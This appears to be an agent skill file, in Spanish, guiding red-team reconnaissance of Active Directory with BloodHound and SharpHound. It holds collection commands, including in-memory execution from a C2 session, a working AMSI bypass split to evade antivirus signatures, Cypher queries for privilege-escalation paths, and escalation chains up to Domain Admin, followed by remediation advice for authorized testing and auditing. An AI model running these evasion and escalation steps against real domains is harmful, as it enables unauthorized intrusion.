---
name: realizar-analisis-de-active-directory-con-bloodhound
description: Utiliza BloodHound y SharpHound (o AzureHound) para enumerar relaciones
  de Active Directory y graficar rutas de ataque desde un usuario comprometido hasta
  Domain Admin. Úsalo al realizar reconocimiento red team en AD, mapear cadenas de
  escalada de privilegios desde membresías de grupos, ACL y confianzas, o auditar
  AD en busca de configuraciones incorrectas explotables.
domain: cybersecurity
subdomain: red-teaming
tags:
- bloodhound
- active-directory
- sharphound
- ruta-de-ataque
- enumeracion-ad
- teoria-de-grafos
- escalada-de-privilegios
d3fend_techniques:
- Restore Access
- Password Authentication
- Biometric Authentication
- Strong Password Policy
- Restore User Account Access
nist_csf:
- ID.RA-01
- GV.OV-02
- DE.AE-07
mitre_attack:
- T1595
- T1190
- T1059
- T1078
- T1068
---

# Análisis de Active Directory con BloodHound

## Descripción general

BloodHound es una herramienta de reconocimiento de Active Directory de código abierto que utiliza teoría de grafos para revelar relaciones ocultas, rutas de ataque y oportunidades de escalada de privilegios dentro de entornos AD. Al recopilar datos con SharpHound (o AzureHound para Azure AD), BloodHound visualiza cómo un atacante puede escalar desde un usuario de bajos privilegios hasta Domain Admin mediante cadenas de configuraciones incorrectas, membresías de grupos, abusos de ACL y relaciones de confianza. MITRE ATT&CK clasifica BloodHound como el software S0521.

## Cuándo utilizarlo

- Al realizar evaluaciones de seguridad que involucren análisis de Active Directory con BloodHound
- Al seguir procedimientos de respuesta a incidentes para eventos de seguridad relacionados
- Al ejecutar pruebas de seguridad o actividades de auditoría programadas
- Al validar controles de seguridad mediante pruebas prácticas

## Requisitos previos

- Punto de apoyo inicial en un sistema Windows unido al dominio (o credenciales válidas de dominio)
- BloodHound CE (Community Edition) o BloodHound Legacy 4.x instalado
- Recolector SharpHound (binario C# o módulo de PowerShell)
- Base de datos Neo4j (Legacy) o PostgreSQL (CE)
- Acceso de red a los controladores de dominio (LDAP TCP/389, LDAPS TCP/636)

> **Aviso legal:** Esta habilidad está destinada únicamente a pruebas de seguridad autorizadas y fines educativos. El uso no autorizado contra sistemas que no te pertenecen o para los cuales no tienes permiso por escrito es ilegal y puede violar las leyes de fraude informático.

## Mapeo a MITRE ATT&CK

| ID de técnica | Nombre | Táctica |
|---|---|---|
| T1087.002 | Descubrimiento de cuentas: Cuenta de dominio | Descubrimiento |
| T1069.002 | Descubrimiento de grupos de permisos: Grupos de dominio | Descubrimiento |
| T1018 | Descubrimiento de sistemas remotos | Descubrimiento |
| T1482 | Descubrimiento de confianzas de dominio | Descubrimiento |
| T1615 | Descubrimiento de Directivas de Grupo | Descubrimiento |
| T1069.001 | Descubrimiento de grupos de permisos: Grupos locales | Descubrimiento |

## Paso 1: Recopilación de datos con SharpHound

### SharpHound.exe (preferido por OPSEC)

```powershell
# Collect all data types (Users, Groups, Computers, Sessions, ACLs, Trusts, GPOs)
.\SharpHound.exe -c All --outputdirectory C:\Temp --zipfilename bloodhound_data.zip

# Stealth mode - collect only structure data (no session enumeration)
.\SharpHound.exe -c DCOnly --outputdirectory C:\Temp

# Collect with specific domain and credentials
.\SharpHound.exe -c All -d corp.local --ldapusername svc_enum --ldappassword Password123

# Loop collection - collect sessions over time for better coverage
.\SharpHound.exe -c Session --loop --loopduration 02:00:00 --loopinterval 00:05:00

# Collect from Havoc C2 Demon session (in-memory)
dotnet inline-execute /tools/SharpHound.exe -c All --memcache --outputdirectory C:\Temp
```

### Invoke-BloodHound (PowerShell)

```powershell
# Import and run
Import-Module .\SharpHound.ps1
Invoke-BloodHound -CollectionMethod All -OutputDirectory C:\Temp -ZipFileName bh.zip

# AMSI bypass before loading (if needed) — strings split to avoid AV signature matching
$t = 'System.Management.Automation.Am' + 'siUtils'
[Ref].Assembly.GetType($t).GetField(('am' + 'siInitFailed'),'NonPublic,Static').SetValue($null,$true)
```

### AzureHound (Azure AD)

```bash
# Collect Azure AD data
azurehound list -t <tenant-id> --refresh-token <token> -o azure_data.json

# Or using AzureHound PowerShell
Import-Module .\AzureHound.ps1
Invoke-AzureHound
```

## Paso 2: Importar datos en BloodHound

### BloodHound CE (v5+)

```bash
# Start BloodHound CE with Docker
curl -L https://ghst.ly/getbhce | docker compose -f - up

# Access web interface at https://localhost:8080
# Default credentials: admin / bloodhound
# Upload ZIP file via GUI: Upload Data > Select File
```

### BloodHound Legacy

```bash
# Start Neo4j
sudo neo4j start
# Access Neo4j at http://localhost:7474 (default neo4j:neo4j)

# Start BloodHound GUI
./BloodHound --no-sandbox

# Drag and drop ZIP file into BloodHound GUI
```

## Paso 3: Análisis de rutas de ataque

### Consultas preconfiguradas (las más críticas)

```cypher
-- Find all Domain Admins
MATCH (n:Group) WHERE n.name =~ '(?i).*domain admins.*' RETURN n

-- Shortest path from owned user to Domain Admin
MATCH p=shortestPath((u:User {owned:true})-[*1..]->(g:Group {name:'DOMAIN ADMINS@CORP.LOCAL'}))
RETURN p

-- Find Kerberoastable users with path to DA
MATCH (u:User {hasspn:true})
MATCH p=shortestPath((u)-[*1..]->(g:Group {name:'DOMAIN ADMINS@CORP.LOCAL'}))
RETURN p

-- Find AS-REP Roastable users
MATCH (u:User {dontreqpreauth:true}) RETURN u.name, u.displayname

-- Users with DCSync rights
MATCH p=(n1)-[:MemberOf|GetChanges*1..]->(u:Domain)
MATCH p2=(n1)-[:MemberOf|GetChangesAll*1..]->(u)
RETURN n1.name

-- Find computers where Domain Users are local admin
MATCH p=(m:Group {name:'DOMAIN USERS@CORP.LOCAL'})-[:AdminTo]->(c:Computer) RETURN p

-- Find unconstrained delegation computers
MATCH (c:Computer {unconstraineddelegation:true}) RETURN c.name

-- Find constrained delegation abuse paths
MATCH (u) WHERE u.allowedtodelegate IS NOT NULL RETURN u.name, u.allowedtodelegate

-- GPO abuse paths
MATCH p=(g:GPO)-[r:GpLink]->(ou:OU)-[r2:Contains*1..]->(c:Computer)
RETURN p LIMIT 50

-- Find all sessions on high-value targets
MATCH (c:Computer)-[:HasSession]->(u:User)-[:MemberOf*1..]->(g:Group {highvalue:true})
RETURN c.name, u.name, g.name
```

### Consultas Cypher personalizadas

```cypher
-- Find users with GenericAll on other users (password reset path)
MATCH p=(u1:User)-[:GenericAll]->(u2:User) RETURN u1.name, u2.name

-- Find WriteDACL paths (ACL abuse)
MATCH p=(n)-[:WriteDacl]->(m) WHERE n<>m RETURN p LIMIT 50

-- Find AddMember rights to privileged groups
MATCH p=(n)-[:AddMember]->(g:Group {highvalue:true}) RETURN n.name, g.name

-- Map trust relationships
MATCH p=(d1:Domain)-[:TrustedBy]->(d2:Domain) RETURN d1.name, d2.name

-- Find service accounts with admin access
MATCH (u:User {hasspn:true})-[:AdminTo]->(c:Computer) RETURN u.name, c.name
```

## Paso 4: Rutas de ataque comunes

### Ruta 1: Kerberoasting hacia DA

```
User (owned) -> Kerberoastable SVC Account -> Crack Hash -> SVC is AdminTo Server ->
Server HasSession DA -> Steal Token -> Domain Admin
```

### Ruta 2: Cadena de abuso de ACL

```
User (owned) -> GenericAll on User2 -> Reset Password -> User2 MemberOf ->
IT Admins -> AdminTo DC -> Domain Admin
```

### Ruta 3: Delegación sin restricciones

```
User (owned) -> AdminTo Server (Unconstrained Delegation) ->
Coerce DC Auth (PrinterBug/PetitPotam) -> Capture TGT -> DCSync
```

### Ruta 4: Abuso de GPO

```
User (owned) -> GenericWrite on GPO -> Modify GPO -> Scheduled Task on OU Computers ->
Code Execution as SYSTEM
```

## Paso 5: Recomendaciones de remediación

| Hallazgo | Riesgo | Remediación |
|---|---|---|
| Cuentas DA susceptibles a Kerberoasting | Crítica | Usar gMSA, rotar contraseñas y usar solo AES |
| Delegación sin restricciones | Crítica | Migrar a delegación restringida o RBCD |
| Usuarios de dominio como administradores locales | Alta | Eliminar DA de administradores locales y usar LAPS |
| Permisos ACL excesivos | Alta | Auditar y reducir permisos GenericAll/WriteDACL |
| Sesiones de administrador inactivas | Media | Implementar limpieza de sesiones y restringir RDP |
| Abuso de confianza entre dominios | Alta | Revisar la dirección de la confianza y el filtrado de SID |

## Referencias

- BloodHound GitHub: https://github.com/BloodHoundAD/BloodHound
- BloodHound CE: https://github.com/SpecterOps/BloodHound
- SharpHound: https://github.com/BloodHoundAD/SharpHound
- MITRE ATT&CK S0521: https://attack.mitre.org/software/S0521/
- Documentación de SpecterOps BloodHound: https://bloodhound.readthedocs.io/
